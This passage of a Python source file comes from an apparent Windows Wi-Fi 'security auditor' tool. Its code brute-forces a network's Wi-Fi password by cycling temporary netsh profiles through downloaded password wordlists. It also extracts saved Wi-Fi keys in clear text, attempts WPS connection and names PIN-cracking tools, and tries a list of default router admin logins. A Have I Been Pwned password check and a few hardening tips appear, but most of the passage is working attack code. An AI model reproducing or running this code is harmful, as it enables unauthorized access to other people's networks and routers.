            log(f"   3. Disable WPS completely")
            log(f"   4. Change default router admin credentials")

        return ""

    def _check_saved_profiles(self, target_ssid):
        """Check if password is saved in Windows"""
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                  capture_output=True, text=True, timeout=10)
            profiles = []
            for line in result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line:
                    profiles.append(m.group(1).strip())

            for ssid in profiles:
                if ssid.lower() == target_ssid.lower():
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={ssid}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m:
                                return m.group(1).strip()
            return None
        except:
            return None

    def _try_passwords(self, ssid, passwords, log_callback):
        """Try connecting with each password using netsh"""
        log_callback(f"   This may take a while... testing passwords")

        tried = 0
        for i, password in enumerate(passwords):
            if not password or len(password) < 8:
                continue

            tried += 1
            if tried % 5 == 0:
                log_callback(f"   Progress: {tried}/{len(passwords)} tried...")

            try:
                # Create a temporary WiFi profile with this password
                profile_xml = self._create_profile_xml(ssid, password)
                profile_file = os.path.join(os.environ.get('TEMP', 'C:\\Windows\\Temp'),
                                           f'_nsa_temp_{ssid}.xml')

                with open(profile_file, 'w') as f:
                    f.write(profile_xml)

                # Add profile
                subprocess.run(['netsh', 'wlan', 'add', 'profile',
                              f'filename={profile_file}'],
                             capture_output=True, timeout=15)

                # Try to connect
                connect_result = subprocess.run(
                    ['netsh', 'wlan', 'connect', f'name={ssid}'],
                    capture_output=True, text=True, timeout=20)

                # Clean up profile
                subprocess.run(['netsh', 'wlan', 'delete', 'profile',
                              f'name={ssid}'],
                             capture_output=True, timeout=10)

                # Remove temp file
                try: os.remove(profile_file)
                except: pass

                # Check if connected
                if 'Connection request was completed successfully' in connect_result.stdout:
                    # Verify by checking if we're now connected to this SSID
                    check = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                         capture_output=True, text=True, timeout=10)
                    if ssid in check.stdout:
                        log_callback(f"   ✅ Connected with: {password}")
                        return password

            except Exception as e:
                # Clean up on error
                try:
                    subprocess.run(['netsh', 'wlan', 'delete', 'profile',
                                  f'name={ssid}'],
                                 capture_output=True, timeout=10)
                    os.remove(profile_file)
                except:
                    pass

        log_callback(f"   ❌ None of {tried} passwords worked")
        return None

    def _create_profile_xml(self, ssid, password):
        """Create a WPA2 WiFi profile XML"""
        return f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{ssid}</name>
    <SSIDConfig>
        <SSID>
            <name>{ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>auto</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""

    def _try_wps(self, ssid, log_callback):
        """Try WPS connection"""
        log_callback("   Checking WPS availability...")
        try:
            # Try WPS push button method
            result = subprocess.run(
                ['netsh', 'wlan', 'connect', f'name={ssid}', 'wps=yes'],
                capture_output=True, text=True, timeout=15)

            output = result.stdout + result.stderr

            if 'WPS' in output.upper() and ('success' in output.lower() or 'connected' in output.lower()):
                log_callback(f"   WPS connection initiated!")
                # Wait and check
                import time
                time.sleep(3)
                check = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                     capture_output=True, text=True, timeout=10)
                if ssid in check.stdout:
                    log_callback(f"   Successfully connected via WPS!")
                    return True

            if 'WPS' in output.upper():
                log_callback(f"   WPS is AVAILABLE on this router")
                log_callback(f"   If enabled, PIN can be cracked in 4-10 hours")
                log_callback(f"   Using tools like 'reaver' or 'bully' on Linux")
                return False
            else:
                log_callback(f"   WPS may not be available or is disabled")

        except Exception as e:
            log_callback(f"   WPS check failed: {str(e)[:80]}")

        return False

    def _try_router_admin(self, ssid, log_callback):
        """Try common router admin credentials"""
        log_callback("   Attempting router admin login...")

        # Detect gateway
        gateway = None
        try:
            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
            for line in ipconfig.stdout.split('\n'):
                if 'Default Gateway' in line:
                    m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if m and m.group(1) != '0.0.0.0':
                        gateway = m.group(1)
                        break
        except:
            pass

        if not gateway:
            log_callback("   Could not detect router gateway")
            # Try common gateways
            for gw in ['192.168.1.1', '192.168.0.1', '192.168.1.254', '192.168.0.254']:
                log_callback(f"   Trying {gw}...")
                if self._test_router_login(gw, log_callback):
                    return True
        else:
            log_callback(f"   Router at: {gateway}")
            return self._test_router_login(gateway, log_callback)

        return False

    def _test_router_login(self, gateway, log_callback):
        """Test default credentials against router admin"""
        credentials = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('admin', '1234'),
            ('admin', ''),
            ('admin', 'password123'),
            ('admin', 'admin123'),
            ('root', 'admin'),
            ('root', 'root'),
            ('user', 'user'),
            ('admin', 'jiocentrum'),
        ]

        for username, password in credentials:
            try:
                import urllib.request
                import base64

                url = f"http://{gateway}/"
                auth = base64.b64encode(f"{username}:{password}".encode()).decode()

                req = urllib.request.Request(url)
                req.add_header('Authorization', f'Basic {auth}')
                req.add_header('User-Agent', 'Mozilla/5.0')

                try:
                    response = urllib.request.urlopen(req, timeout=5)
                    status = response.getcode()

                    if status == 200:
                        content = response.read().decode('utf-8', errors='ignore')[:500].lower()
                        # Check if we got a real page, not a login page
                        if 'login' not in content and 'password' not in content and '401' not in str(status):
                            log_callback(f"   🔴 ROUTER ACCESSIBLE with: {username}/{password}")
                            return True
                except urllib.error.HTTPError as e:
                    if e.code == 401:
                        continue  # Wrong credentials, try next
                    elif e.code == 200:
                        log_callback(f"   🔴 Possible access with: {username}/{password}")
                        return True
                except:
                    continue

            except ImportError:
                # Fallback to curl-like approach
                try:
                    # Use PowerShell for HTTP request
                    ps_cmd = f"Invoke-WebRequest -Uri http://{gateway}/ -Credential (New-Object PSCredential('{username}',(ConvertTo-SecureString '{password}' -AsPlainText -Force))) -TimeoutSec 5 -UseBasicParsing"
                    result = subprocess.run(['powershell', '-Command', ps_cmd],
                                          capture_output=True, timeout=10)
                    if result.returncode == 0 and '200' in str(result.stdout[:100]):
                        log_callback(f"   🔴 ROUTER ACCESSIBLE with: {username}/{password}")
                        return True
                except:
                    continue
            except:
                continue

        log_callback(f"   ❌ Could not access router with defaults")
        return False


# =============================================================================
# WORDLIST MANAGER - Downloads real password dictionaries from public sources
# =============================================================================

class WordlistManager:
    """SQLite-backed password wordlist database for efficient storage and querying"""

    def __init__(self, wordlist_dir):
        self.wordlist_dir = wordlist_dir
        os.makedirs(wordlist_dir, exist_ok=True)
        self.db_path = os.path.join(wordlist_dir, 'passwords.db')
        self._init_db()

    def _init_db(self):
        """Initialize SQLite database with schema"""
        with sqlite3.connect(self.db_path) as conn:
            conn.execute('''
                CREATE TABLE IF NOT EXISTS passwords (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    password TEXT NOT NULL UNIQUE,
                    length INTEGER,
                    source TEXT,
                    date_added TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            conn.execute('''
                CREATE TABLE IF NOT EXISTS sources (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    name TEXT NOT NULL UNIQUE,
                    url TEXT,
                    password_count INTEGER DEFAULT 0,
                    last_updated TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            conn.execute('CREATE INDEX IF NOT EXISTS idx_pw ON passwords(password)')
            conn.execute('CREATE INDEX IF NOT EXISTS idx_len ON passwords(length)')
            conn.commit()

    def count(self):
        """Total unique passwords in DB"""
        with sqlite3.connect(self.db_path) as conn:
            return conn.execute('SELECT COUNT(*) FROM passwords').fetchone()[0]

    def get_passwords(self, limit=None):
        """Get all passwords from DB"""
        with sqlite3.connect(self.db_path) as conn:
            if limit:
                rows = conn.execute('SELECT password FROM passwords ORDER BY id LIMIT ?', (limit,)).fetchall()
            else:
                rows = conn.execute('SELECT password FROM passwords ORDER BY id').fetchall()
            passwords = [r[0] for r in rows]

        if not passwords:
            return ["12345678", "password", "admin", "qwerty123", "password123",
                    "123456789", "welcome", "letmein", "iloveyou", "sunshine"]
        return passwords

    def get_stats(self):
        """Get DB statistics"""
        with sqlite3.connect(self.db_path) as conn:
            total = conn.execute('SELECT COUNT(*) FROM passwords').fetchone()[0]
            sources = conn.execute('SELECT name, password_count, last_updated FROM sources ORDER BY name').fetchall()
            lengths = conn.execute(
                'SELECT length, COUNT(*) as cnt FROM passwords GROUP BY length ORDER BY cnt DESC LIMIT 5'
            ).fetchall()
        return {
            'total': total,
            'sources': sources,
            'top_lengths': lengths
        }

    def download_wordlist(self, url, source_name, log_callback=None):
        """Download wordlist from URL and import into SQLite DB"""
        def log(msg):
            if log_callback: log_callback(msg)

        # Check if source already imported
        with sqlite3.connect(self.db_path) as conn:
            existing = conn.execute('SELECT last_updated FROM sources WHERE name=?', (source_name,)).fetchone()
            if existing:
                log(f"   Source '{source_name}' already imported on {existing[0]}")
                log(f"   Use 'Update' to refresh this source")
                return self.count()

        log(f"   Fetching from: {url[:80]}...")
        try:
            req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
            with urllib.request.urlopen(req, timeout=60) as response:
                data = response.read().decode('utf-8', errors='ignore')

            lines = [l.strip() for l in data.splitlines() if l.strip() and len(l.strip()) >= 8]
            log(f"   Downloaded {len(lines)} lines, importing to database...")

            imported = self._import_passwords(lines, source_name, log)
            log(f"   ✅ Imported {imported} unique passwords from {source_name}")
            return self.count()

        except urllib.error.HTTPError as e:
            log(f"   HTTP Error {e.code}")
            raise
        except Exception as e:
            log(f"   Download failed: {str(e)[:80]}")
            raise

    def update_source(self, source_name, log_callback=None):
        """Re-download and update an existing source"""
        def log(msg):
            if log_callback: log_callback(msg)

        with sqlite3.connect(self.db_path) as conn:
            row = conn.execute('SELECT url FROM sources WHERE name=?', (source_name,)).fetchone()
            if not row:
                log(f"   Source '{source_name}' not found")
                return 0

            url = row[0]
            # Delete old passwords from this source
            conn.execute('DELETE FROM passwords WHERE source=?', (source_name,))
            conn.execute('DELETE FROM sources WHERE name=?', (source_name,))
            conn.commit()

        log(f"   Updating '{source_name}' from {url[:80]}...")
        try:
            req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
            with urllib.request.urlopen(req, timeout=60) as response:
                data = response.read().decode('utf-8', errors='ignore')

            lines = [l.strip() for l in data.splitlines() if l.strip() and len(l.strip()) >= 8]
            imported = self._import_passwords(lines, source_name, log)
            log(f"   ✅ Updated: {imported} passwords from {source_name}")
            return imported
        except Exception as e:
            log(f"   Update failed: {str(e)[:80]}")
            raise

    def _import_passwords(self, passwords, source_name, log_callback=None):
        """Bulk import passwords into SQLite"""
        def log(msg):
            if log_callback: log_callback(msg)

        imported = 0
        batch = []
        batch_size = 5000

        with sqlite3.connect(self.db_path) as conn:
            for pw in passwords:
                batch.append((pw, len(pw), source_name))
                if len(batch) >= batch_size:
                    for item in batch:
                        try:
                            conn.execute(
                                'INSERT OR IGNORE INTO passwords(password, length, source) VALUES(?,?,?)',
                                item
                            )
                            if conn.total_changes > imported:
                                imported += 1
                        except:
                            pass
                    conn.commit()
                    if log_callback:
                        log(f"   Progress: {imported} imported...")
                    batch = []

            # Final batch
            if batch:
                for item in batch:
                    try:
                        conn.execute(
                            'INSERT OR IGNORE INTO passwords(password, length, source) VALUES(?,?,?)',
                            item
                        )
                        if conn.total_changes > imported:
                            imported += 1
                    except:
                        pass
                conn.commit()

            # Record source
            conn.execute(
                'INSERT OR REPLACE INTO sources(name, url, password_count, last_updated) VALUES(?,?,?,?)',
                (source_name, '', imported, datetime.now().strftime('%Y-%m-%d %H:%M:%S'))
            )
            conn.commit()

        return imported

    def load_local_file(self, filepath):
        """Import passwords from a local file into DB"""
        if not os.path.exists(filepath):
            return 0
        source_name = os.path.basename(filepath)
        try:
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                lines = [l.strip() for l in f if l.strip() and len(l.strip()) >= 8]
            return self._import_passwords(lines, source_name)
        except:
            return 0

    def search_password(self, password):
        """Check if password exists in DB"""
        with sqlite3.connect(self.db_path) as conn:
            row = conn.execute(
                'SELECT password, source, date_added FROM passwords WHERE password=?',
                (password,)
            ).fetchone()
            if row:
                return {'password': row[0], 'source': row[1], 'date_added': row[2]}
        return None


# =============================================================================
# HAVE I BEEN PWNED API CHECKER - Real breach database check via k-anonymity
# =============================================================================

class HIBPChecker:
    """Check passwords against real breach database using k-anonymity API"""
    API_URL = "https://api.pwnedpasswords.com/range/"

    def check_password(self, password):
        """Check if password has been in real breaches. Returns (count, breaches_info)"""
        sha1_hash = hashlib.sha1(password.encode('utf-8')).hexdigest().upper()
        prefix = sha1_hash[:5]
        suffix = sha1_hash[5:]

        try:
            req = urllib.request.Request(
                self.API_URL + prefix,
                headers={'User-Agent': 'NetworkSecurityAuditor', 'Add-Padding': 'true'}
            )
            with urllib.request.urlopen(req, timeout=10) as response:
                data = response.read().decode('utf-8')

            for line in data.splitlines():
                parts = line.split(':')
                if len(parts) == 2 and parts[0].strip() == suffix:
                    count = int(parts[1].strip())
                    return count, self._get_breach_info(count)

            return 0, "Not found in any known breaches"

        except Exception as e:
            return -1, f"API error: {str(e)[:80]}"

    def _get_breach_info(self, count):
        if count > 10_000_000:
            return f"Found {count:,} times - EXTREMELY common breach password"
        elif count > 1_000_000:
            return f"Found {count:,} times - Very common breach password"
        elif count > 100_000:
            return f"Found {count:,} times - Common breach password"
        elif count > 10_000:
            return f"Found {count:,} times"
        elif count > 100:
            return f"Found {count:,} times"
        else:
            return f"Found {count} times - Rare but still breached"


def main():
    root = tk.Tk()
    app = NetworkSecurityAuditor(root)
    root.mainloop()

if __name__ == "__main__":
    main()